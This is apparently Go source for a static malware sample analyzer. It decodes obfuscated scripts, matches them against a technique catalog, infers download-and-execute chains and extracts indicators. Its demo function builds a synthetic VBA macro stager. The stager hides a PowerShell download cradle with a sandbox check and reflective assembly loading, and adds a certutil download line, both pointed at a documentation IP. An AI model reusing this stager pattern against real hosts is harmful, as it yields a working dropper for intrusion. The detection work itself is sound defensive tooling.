package main

import (
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
)

// ====================================================================
//  SAMPLE ANALYZER v1 — layered decode, per-technique aggregation,
//  kill-chain inference. Static only: nothing is executed or fetched.
// ====================================================================

// layer is one view of the sample: the raw text, or text recovered by a decoder.
type layer struct {
	Name  string // "raw", "strings", "base64 @L12", …
	Depth int
	Text  string
}

const maxLayers = 64
const maxLayerBytes = 4 << 20

var (
	reEncCmd   = regexp.MustCompile(`(?i)-e(?:nc(?:odedcommand)?|c)?\s+([A-Za-z0-9+/]{16,}={0,2})`)
	reB64Lit   = regexp.MustCompile(`(?i)(?:FromBase64String\s*\(\s*['"]|atob\s*\(\s*['"]|b64decode\s*\(\s*b?['"]|echo\s+['"]?)([A-Za-z0-9+/]{16,}={0,2})`)
	reB64Blob  = regexp.MustCompile(`[A-Za-z0-9+/]{40,}={0,2}`)
	reHexBlob  = regexp.MustCompile(`(?i)(?:\\x[0-9a-f]{2}){10,}|(?:0x[0-9a-f]{2}\s*,\s*){10,}0x[0-9a-f]{2}|\b[0-9a-f]{40,}\b`)
	reCharCode = regexp.MustCompile(`(?i)(?:\[char\]\s*\(?\s*\d{2,3}\s*\)?\s*\+?\s*){6,}|(?:chr\(\d{2,3}\)\s*[&+]\s*){6,}chr\(\d{2,3}\)|fromcharcode\(\s*(?:\d{2,3}\s*,\s*){5,}\d{2,3}\s*\)`)
	reDigits   = regexp.MustCompile(`\d{2,3}`)
	reConcat   = regexp.MustCompile(`['"]\s*\+\s*['"]|['"]\s*&\s*['"]`)
	reTick     = regexp.MustCompile("`([A-Za-z])")
)

// isBinary reports whether data looks like a binary file rather than text.
func isBinary(b []byte) bool {
	n := len(b)
	if n > 8192 {
		n = 8192
	}
	for _, c := range b[:n] {
		if c == 0 {
			return true
		}
	}
	return n > 0 && !isMostlyPrintable(b[:n])
}

// extractStrings pulls ASCII and UTF-16LE strings (≥ min chars) out of a
// binary, one per line, so markers can be matched against a PE/ELF/doc.
func extractStrings(b []byte, min int) string {
	var sb strings.Builder
	var cur []byte
	flush := func() {
		if len(cur) >= min {
			sb.Write(cur)
			sb.WriteByte('\n')
		}
		cur = cur[:0]
	}
	for _, c := range b {
		if c >= 0x20 && c < 0x7f || c == '\t' {
			cur = append(cur, c)
		} else {
			flush()
		}
	}
	flush()
	for start := 0; start < 2; start++ { // UTF-16LE at both alignments
		for i := start; i+1 < len(b); i += 2 {
			if b[i+1] == 0 && b[i] >= 0x20 && b[i] < 0x7f {
				cur = append(cur, b[i])
			} else {
				flush()
			}
		}
		flush()
	}
	return sb.String()
}

// decodeLayers recursively recovers obfuscated text (PowerShell
// -EncodedCommand, base64 literals and blobs, hex / \x escapes, char-code
// arrays, string concatenation, PowerShell backtick escapes) up to depth 3.
func decodeLayers(first layer) []layer {
	out := []layer{first}
	seen := map[string]bool{first.Text: true}
	total := len(first.Text)
	push := func(name string, depth int, txt string) {
		txt = strings.TrimSpace(txt)
		if len(txt) < 8 || seen[txt] || len(out) >= maxLayers || total+len(txt) > maxLayerBytes {
			return
		}
		seen[txt] = true
		total += len(txt)
		out = append(out, layer{Name: name, Depth: depth, Text: txt})
	}
	for i := 0; i < len(out); i++ {
		l := out[i]
		if l.Depth >= 3 {
			continue
		}
		d := l.Depth + 1
		lineOf := func(off int) int { return strings.Count(l.Text[:off], "\n") + 1 }
		where := func(off int) string {
			if l.Name == "raw" || l.Name == "strings" {
				return fmt.Sprintf(" @L%d", lineOf(off))
			}
			return " in " + l.Name
		}
		for _, m := range reEncCmd.FindAllStringSubmatchIndex(l.Text, -1) {
			if s, ok := tryBase64UTF16(l.Text[m[2]:m[3]]); ok {
				push("PowerShell -EncodedCommand"+where(m[0]), d, s)
			}
		}
		for _, m := range reB64Lit.FindAllStringSubmatchIndex(l.Text, -1) {
			tok := l.Text[m[2]:m[3]]
			if s, ok := tryBase64(tok); ok {
				push("base64 literal"+where(m[0]), d, s)
			} else if s, ok := tryBase64UTF16(tok); ok {
				push("base64 (UTF-16)"+where(m[0]), d, s)
			}
		}
		for _, m := range reB64Blob.FindAllStringIndex(l.Text, 200) {
			tok := l.Text[m[0]:m[1]]
			if s, ok := tryBase64(tok); ok {
				push("base64 blob"+where(m[0]), d, s)
			} else if s, ok := tryBase64UTF16(tok); ok {
				push("base64 blob (UTF-16)"+where(m[0]), d, s)
			}
		}
		for _, m := range reHexBlob.FindAllStringIndex(l.Text, 100) {
			tok := strings.NewReplacer("\\x", "", "\\X", "", "0x", "", "0X", "", ",", "", " ", "").Replace(l.Text[m[0]:m[1]])
			if s, ok := hexDecodeStr(tok); ok {
				push("hex"+where(m[0]), d, s)
			}
		}
		for _, m := range reCharCode.FindAllStringIndex(l.Text, 100) {
			var b []byte
			for _, n := range reDigits.FindAllString(l.Text[m[0]:m[1]], -1) {
				if v, err := strconv.Atoi(n); err == nil && v < 256 {
					b = append(b, byte(v))
				}
			}
			if isMostlyPrintable(b) {
				push("char-code array"+where(m[0]), d, string(b))
			}
		}
		// concatenation / backtick obfuscation: 'Down'+'load' , D`own`load
		norm := reTick.ReplaceAllString(reConcat.ReplaceAllString(l.Text, ""), "$1")
		if norm != l.Text {
			push("de-concatenated "+l.Name, l.Depth, norm)
		}
	}
	return out
}

// techniqueHit aggregates every marker hit of one catalog entry in a sample.
type techniqueHit struct {
	entry   CatalogEntry
	markers map[string]bool
	hits    []string // "layer:Lnn: text"
	line    int
	layers  map[string]bool
}

// Primitive groups used for kill-chain inference.
var (
	downloadIDs = map[string]bool{"DR-POWERSHELL": true, "DR-CERTUTIL": true, "DR-BITS": true, "DR-CURLWGET": true,
		"DR-VBS": true, "DR-JSCRIPT": true, "DR-MSHTA": true, "DR-REGSVR": true, "DR-TEMPLATE": true, "DR-WEBDAV": true,
		"DR-SMB": true, "DR-PASTEBIN": true, "DR-MACRO": true, "DR-PYTHON": true}
	executeIDs = map[string]bool{"DR-SHELLCODE": true, "DR-PROCESSINJ": true, "DR-EARLYBIRD": true, "DR-PHOLLOW": true,
		"DR-DOTNET": true, "DR-REFLECTIVE": true, "DR-RUNDLL": true, "DR-WMI": true, "DR-MSBUILD": true,
		"DR-INSTALLUTIL": true, "DR-DISKLESS": true}
	evasionIDs = map[string]bool{"DR-SANDBOX": true, "DR-MOTW": true}
	reExec     = regexp.MustCompile(`(?i)\bIEX\b|Invoke-Expression|Start-Process|\.ShellExecute|Shell\.Run|WScript\.Shell.*\.Run|\|\s*(?:ba|z|da)?sh\b|chmod\s+\+x\s+\S+\s*(?:&&|;)\s*\./|os\.system|subprocess\.(?:Popen|call|run)|\bexec\s*\(`)
)

func downgrade(sev string, steps int) string {
	order := []string{"info", "low", "medium", "high", "critical"}
	i := sevRank[strings.ToLower(sev)] - 1
	if i < 0 {
		i = 0
	}
	i -= steps
	if i < 0 {
		i = 0
	}
	return order[i]
}

// analysisResult is a full static analysis of one sample.
type analysisResult struct {
	Report   Report
	Layers   []layer
	Binary   bool
	Entropy  float64
	Chain    []string
	IOCs     map[string][]string
	Decoded  int
	MaxDepth int
}

// analyzeSample runs layered decoding, marker aggregation, chain inference,
// embedded-blob detection and IOC extraction over one sample.
func analyzeSample(name string, data []byte, withIOCs bool) analysisResult {
	res := analysisResult{Binary: isBinary(data), Entropy: shannonEntropy(data)}
	first := layer{Name: "raw", Text: string(data)}
	if res.Binary {
		first = layer{Name: "strings", Text: extractStrings(data, 6)}
	}
	res.Layers = decodeLayers(first)
	for _, l := range res.Layers {
		if l.Depth > res.MaxDepth {
			res.MaxDepth = l.Depth
		}
		if l.Depth > 0 {
			res.Decoded++
		}
	}
	markers := buildMarkers()
	hits := map[string]*techniqueHit{}
	var order []string
	execHit, execEv := false, ""
	for _, l := range res.Layers {
		for ln, text := range strings.Split(l.Text, "\n") {
			if strings.TrimSpace(text) == "" {
				continue
			}
			for _, cm := range markers {
				if cm.re != nil && !cm.re.MatchString(text) || cm.re == nil && !strings.Contains(strings.ToLower(text), strings.ToLower(cm.raw)) {
					continue
				}
				h := hits[cm.entry.ID]
				if h == nil {
					h = &techniqueHit{entry: cm.entry, markers: map[string]bool{}, line: ln + 1, layers: map[string]bool{}}
					hits[cm.entry.ID] = h
					order = append(order, cm.entry.ID)
				}
				h.markers[cm.raw] = true
				h.layers[l.Name] = true
				if len(h.hits) < 4 {
					ev := strings.TrimSpace(text)
					if len(ev) > 140 {
						ev = ev[:140] + "…"
					}
					h.hits = append(h.hits, fmt.Sprintf("[%s L%d] %s", l.Name, ln+1, ev))
				}
			}
			if !execHit && reExec.MatchString(text) {
				execHit, execEv = true, fmt.Sprintf("[%s L%d] %s", l.Name, ln+1, trunc(strings.TrimSpace(text), 120))
			}
		}
	}
	var fs []Finding
	strong := map[string]bool{}
	for _, id := range order {
		h := hits[id]
		e := h.entry
		sev := e.Severity
		title := e.Name
		weak := len(e.Markers) >= 2 && len(h.markers) < 2
		if weak {
			sev, title = downgrade(sev, 2), e.Name+" (weak signal: 1 of "+strconv.Itoa(len(e.Markers))+" markers)"
		} else {
			strong[id] = true
		}
		var ls []string
		for k := range h.layers {
			ls = append(ls, k)
		}
		sort.Strings(ls)
		decodedOnly := !h.layers["raw"] && !h.layers["strings"]
		detail := e.Summary
		if decodedOnly {
			detail += " Only visible after decoding (" + strings.Join(ls, ", ") + ")."
		}
		fs = append(fs, Finding{RuleID: id, Title: title, Severity: sev, Score: sevWeight[sev], Tactic: tacticName(e.Tactic),
			Technique: e.Technique, File: name, Line: h.line, Evidence: strings.Join(h.hits, "  ‖  "), Detail: detail,
			Detection: strings.Join(e.Detection, "; "), Refs: e.Refs, Fprint: fingerprint(id, name)})
	}
	// obfuscation layers themselves
	if res.Decoded > 0 {
		var names []string
		for _, l := range res.Layers[1:] {
			if len(names) < 6 {
				names = append(names, l.Name)
			}
		}
		sev := "low"
		if res.MaxDepth >= 2 {
			sev = "medium"
		}
		fs = append(fs, Finding{RuleID: "DR-OBFUSCATION", Title: fmt.Sprintf("Obfuscated content (%d decoded layer(s), depth %d)", res.Decoded, res.MaxDepth),
			Severity: sev, Score: sevWeight[sev], Tactic: "Defense Evasion", Technique: "T1027", File: name,
			Evidence: strings.Join(names, "; "), Detail: "Content was recovered by decoding; nested encoding is typical of staged droppers hiding their next stage.",
			Detection: "Log decoded script blocks (PowerShell 4104 / AMSI) instead of raw command lines", Fprint: fingerprint("obf", name)})
	}
	// kill-chain inference: fetch → run (→ evade)
	var dl, ex, ev []string
	for id := range strong {
		switch {
		case downloadIDs[id]:
			dl = append(dl, id)
		case executeIDs[id]:
			ex = append(ex, id)
		case evasionIDs[id]:
			ev = append(ev, id)
		}
	}
	sort.Strings(dl)
	sort.Strings(ex)
	sort.Strings(ev)
	if len(ex) == 0 && execHit {
		ex = append(ex, "exec-primitive")
	}
	if len(dl) > 0 && len(ex) > 0 {
		sev, title := "high", "Download-and-execute chain"
		if len(ev) > 0 || res.MaxDepth >= 2 {
			sev, title = "critical", "Download-and-execute chain with evasion / layered obfuscation"
		}
		res.Chain = append(append(append([]string{}, dl...), ex...), ev...)
		evid := "fetch: " + strings.Join(dl, ",") + " → run: " + strings.Join(ex, ",")
		if len(ev) > 0 {
			evid += " → evade: " + strings.Join(ev, ",")
		}
		if execEv != "" && ex[0] == "exec-primitive" {
			evid += "  ‖  " + execEv
		}
		fs = append(fs, Finding{RuleID: "DR-CHAIN", Title: title, Severity: sev, Score: sevWeight[sev], Tactic: "Command and Control",
			Technique: "T1105", File: name, Evidence: evid,
			Detail:    "The sample both retrieves content and executes it — the defining behaviour of a dropper/stager.",
			Detection: "Alert on a script interpreter or LOLBin making a network fetch followed by execution/injection in the same process tree", Fprint: fingerprint("chain", name)})
	}
	// large embedded encoded payload in a text sample
	if !res.Binary {
		longest := 0
		for _, m := range reB64Blob.FindAllString(string(data), -1) {
			if len(m) > longest {
				longest = len(m)
			}
		}
		if longest >= 2048 {
			fs = append(fs, Finding{RuleID: "DR-EMBEDDED-BLOB", Title: fmt.Sprintf("Embedded encoded payload (%d chars)", longest),
				Severity: "medium", Score: sevWeight["medium"], Tactic: "Defense Evasion", Technique: "T1027.009", File: name,
				Evidence: fmt.Sprintf("longest base64 run %d chars ≈ %d bytes decoded", longest, longest*3/4),
				Detail:   "A script carrying a large encoded blob usually embeds its next stage (PE, shellcode or archive).", Fprint: fingerprint("blob", name)})
		}
	} else if res.Entropy >= 7.2 {
		fs = append(fs, Finding{RuleID: "DR-PACKED", Title: fmt.Sprintf("Packed or encrypted binary (entropy %.2f)", res.Entropy),
			Severity: "low", Score: sevWeight["low"], Tactic: "Defense Evasion", Technique: "T1027.002", File: name,
			Evidence: entropyGrade(res.Entropy), Detail: "Near-random byte distribution — compressed, packed or encrypted content hides strings from static scanning.", Fprint: fingerprint("ent", name)})
	}
	res.IOCs = map[string][]string{}
	if withIOCs {
		var all strings.Builder
		for _, l := range res.Layers {
			all.WriteString(l.Text + "\n")
		}
		ips, us, ems, paths := extractIOCs(all.String())
		res.IOCs["ip"], res.IOCs["url"], res.IOCs["email"], res.IOCs["path"] = ips, us, ems, paths
		fs = append(fs, iocsToFindings(name, ips, us, ems, paths)...)
	}
	res.Report = buildReport("analyze", name, mergeFindings(fs))
	return res
}

// tacticName maps TA00xx ids to ATT&CK tactic names.
func tacticName(t string) string {
	if n, ok := map[string]string{"TA0001": "Initial Access", "TA0002": "Execution", "TA0003": "Persistence",
		"TA0004": "Privilege Escalation", "TA0005": "Defense Evasion", "TA0006": "Credential Access",
		"TA0007": "Discovery", "TA0008": "Lateral Movement", "TA0009": "Collection", "TA0010": "Exfiltration",
		"TA0011": "Command and Control", "TA0040": "Impact"}[t]; ok {
		return n
	}
	return t
}

// analyzePath reads a file and analyses it.
func analyzePath(path string, withIOCs bool) (analysisResult, error) {
	b, err := os.ReadFile(path)
	if err != nil {
		return analysisResult{}, err
	}
	return analyzeSample(filepath.Base(path), b, withIOCs), nil
}

// demoSample is a synthetic, inert stager used by --demo and the self-test:
// a VBA macro that hides a PowerShell download cradle in -EncodedCommand,
// whose decoded body base64-loads a .NET assembly and checks for a sandbox.
func demoSample() string {
	inner := "$u='http://198.51.100.10/stage2.bin'; $d=(New-Object Net.WebClient).DownloadData($u); " +
		"if((Get-WmiObject Win32_ComputerSystem).Model -match 'VMware|VirtualBox'){exit}; Start-Sleep 90; " +
		"[Reflection.Assembly]::Load($d).EntryPoint.Invoke($null,$null)"
	u16 := make([]byte, 0, len(inner)*2)
	for _, c := range []byte(inner) {
		u16 = append(u16, c, 0)
	}
	enc := base64.StdEncoding.EncodeToString(u16)
	return "' synthetic ODropper lab sample — inert, for detection testing only\n" +
		"Sub AutoOpen()\n" +
		"    Set sh = CreateObject(\"WScript.Shell\")\n" +
		"    sh.Run \"power\" & \"shell -nop -w hidden -enc " + enc + "\", 0\n" +
		"End Sub\n" +
		"' fallback: certutil -urlcache -split -f http://198.51.100.10/p.exe %TEMP%\\p.exe\n"
}
